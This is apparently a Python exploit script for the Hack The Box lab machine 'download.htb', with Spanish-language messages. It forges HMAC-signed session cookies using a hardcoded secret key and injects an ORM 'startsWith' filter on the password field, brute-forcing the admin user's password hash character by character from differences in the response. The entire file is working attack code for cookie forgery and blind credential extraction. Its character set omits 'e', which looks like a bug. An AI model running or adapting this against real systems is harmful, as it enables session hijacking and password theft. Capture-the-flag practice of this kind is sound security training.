import base64, json, hmac, hashlib, requests, signal, sys

key = b'8929874489719802418902487651347865819634518936754'

def exit_handler(para_1, param_2):
    print("\n\n[+] Saliendo..")
    sys.exit(1)

signal.signal(signal.SIGINT, exit_handler)

def generate_cookie(data_cookie):
    download_session =  base64.b64encode(json.dumps(data_cookie).encode()).decode()
    download_session_sig = base64.urlsafe_b64encode(hmac.new(key=key, msg=("download_session="+download_session).encode(), digestmod=hashlib.sha1).digest()).decode().rstrip('=')

    return {
        "download_session":download_session, 
        "download_session.sig": download_session_sig
    }

def main():
    passwd = ""
    
    while True:
        for char in '0123456789abcdf ':
            data_cookie = {
                "user":{
                    "id":1,
                    "password": {
                        "startsWith": passwd + char
                    }
                }
            }
            try:
                response = requests.get('http://download.htb/home/', cookies=generate_cookie(data_cookie))
                
                print(f"Credentials :{passwd}{char}", end="\r")
                if "No files found" not in response.text:
                    passwd +=char
                    break

            except requests.exceptions.RequestException as e:
                print(f"No es posible realizar la peticion web solicitada --> {e}")
        else:
            print()
            break
if __name__ == '__main__':
    main()